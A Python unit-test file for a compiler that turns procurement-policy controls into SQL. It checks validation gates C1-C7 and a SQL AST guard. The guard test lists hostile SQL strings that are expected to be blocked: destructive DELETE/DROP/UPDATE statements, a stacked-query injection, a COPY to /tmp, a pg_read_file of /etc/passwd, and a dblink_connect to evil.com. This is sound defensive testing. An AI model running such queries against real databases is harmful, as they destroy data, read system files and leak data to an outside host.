"""Unit tests for ControlIR validation gates (C1-C7) and SQLGlot AST guard."""

import pytest

from backend.app.compiler.ast_guard import inspect_sql_ast
from backend.app.compiler.control_ir import (
    ApplicabilitySpec,
    ControlIR,
    ControlRequirement,
    PopulationSpec,
    Predicate,
    SourceRef,
)
from backend.app.compiler.validator import validate_control_ir
from backend.app.schemas.enums import ControlStatus


def _base_ir(**overrides: object) -> ControlIR:
    data: dict[str, object] = {
        "control_id": "P2P-001",
        "family": "threshold",
        "source": SourceRef(
            policy_id="POL-1",
            policy_version=1,
            page=1,
            section="4.1",
            clause="Purchase orders exceeding INR 500000 require two approvals.",
        ),
        "objective": "Verify dual approval on high-value POs",
        "population": PopulationSpec(entity="purchase_order", primary_key="po_id"),
        "applicability": ApplicabilitySpec(
            predicates=[
                Predicate(
                    field="purchase_order.amount", operator="gt", value=500000, currency="INR"
                )
            ]
        ),
        "requirement": ControlRequirement(
            operation="count_distinct",
            relationship="po_approvals",
            field="employee_id",
            operator="gte",
            value=2,
        ),
    }
    data.update(overrides)
    return ControlIR(**data)  # type: ignore[arg-type]


def test_validator_passes_complete_ir() -> None:
    doc = "Section 4.1: Purchase orders exceeding INR 500000 require two approvals."
    schema = {"purchase_order": {"po_id", "amount", "issued_at"}}
    report = validate_control_ir(_base_ir(), source_document_text=doc, allowed_schema=schema)
    assert report.valid
    assert report.passed_gates == ["C1", "C2", "C3", "C4", "C5", "C6", "C7"]


@pytest.mark.parametrize(
    ("ir", "doc", "schema", "expected_gate"),
    [
        (_base_ir(), "Completely different text", None, "C1"),
        (_base_ir(objective="   "), None, None, "C2"),
        (
            _base_ir(
                applicability=ApplicabilitySpec(
                    predicates=[
                        Predicate(
                            field="purchase_order.amount",
                            operator="gt",
                            value=500000,
                            currency=None,
                        )
                    ]
                )
            ),
            None,
            None,
            "C3",
        ),
        (_base_ir(status=ControlStatus.AMBIGUOUS), None, None, "C4"),
        (
            _base_ir(
                source=SourceRef(
                    policy_id="POL-1",
                    policy_version=1,
                    page=1,
                    section="4.5",
                    clause="Significant purchases require timely review.",
                )
            ),
            None,
            None,
            "C4",
        ),
        (_base_ir(status=ControlStatus.UNSUPPORTED_CONTROL), None, None, "C5"),
        (_base_ir(), None, {"purchase_order": {"other_col"}}, "C6"),
    ],
)
def test_validator_rejects_gate_violations(
    ir: ControlIR, doc: str | None, schema: dict[str, set[str]] | None, expected_gate: str
) -> None:
    report = validate_control_ir(ir, source_document_text=doc, allowed_schema=schema)
    assert not report.valid
    assert any(err.startswith(expected_gate) for err in report.errors)


def test_ast_guard_allows_cte_select_and_blocks_all_attacks() -> None:
    safe = (
        "WITH x AS (SELECT po_id, amount FROM purchase_orders) "
        "SELECT po_id FROM x WHERE amount > 500000"
    )
    assert inspect_sql_ast(safe).allowed

    attacks = [
        "INSERT INTO purchase_orders (po_id) VALUES ('X')",
        "UPDATE purchase_orders SET amount = 0",
        "DELETE FROM purchase_orders",
        "DROP TABLE purchase_orders",
        "ALTER TABLE purchase_orders ADD COLUMN hack TEXT",
        "CREATE TABLE evil (id INT)",
        "COPY purchase_orders TO '/tmp/leak.csv'",
        "SELECT 1; DELETE FROM vendors",
        "SELECT * FROM pg_catalog.pg_tables",
        "SELECT * FROM application_users",
        "SELECT pg_read_file('/etc/passwd') FROM purchase_orders",
        "SELECT dblink_connect('host=evil.com') FROM purchase_orders",
    ]
    for sql in attacks:
        res = inspect_sql_ast(sql)
        assert not res.allowed, f"Expected denial for: {sql}"
        assert res.security_violation, f"Expected security_violation=True for: {sql}"

    bad_syntax = inspect_sql_ast("SELECT FROM WHERE ???")
    assert not bad_syntax.allowed
    assert not bad_syntax.security_violation
